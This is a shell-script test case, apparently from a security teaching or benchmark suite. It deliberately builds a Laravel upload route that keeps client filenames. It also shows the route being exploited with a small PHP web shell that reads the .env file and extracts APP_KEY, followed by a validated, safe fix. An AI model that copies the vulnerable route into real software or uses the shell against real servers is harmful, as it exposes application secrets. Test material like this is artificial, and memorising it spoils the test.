entry=security/php/upload-keeps-name

unsafe() {
  write routes/api.php <<'E'
  <?php
  Route::post('/photo', function () {
      $file = request()->file('photo');
      $file->move(public_path('photos'), $file->getClientOriginalName());
      return 'Saved';
  });
E
  sed -i "s#commands: #api: __DIR__.'/../routes/api.php',\n        commands: #" bootstrap/app.php
  # A real picture (one pixel), and a text that is PHP code.
  echo 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=' | base64 -d >logo.png
  echo '<?php echo "The key is: ", file_get_contents("../../.env");' >shell.php
}

works() {
  start_laravel
  page /api/photo -F photo=@logo.png | shows Saved
}

attack() {
  start_laravel
  page /api/photo -F photo=@shell.php
  # Open the uploaded file. The server runs it.
  page /photos/shell.php | grep -m1 APP_KEY | sed 's/base64:.*/(the secret key)/' | shows APP_KEY
}

safe() {
  rm -r public/photos
  sed -i "s/  \$file = .*/  request()->validate(['photo' => ['required', 'image']]);\n      \$file = request()->file('photo');/" routes/api.php
  sed -i "s/  \$file->move(.*/  \$file->store('photos', 'public');/" routes/api.php
  php artisan storage:link
}
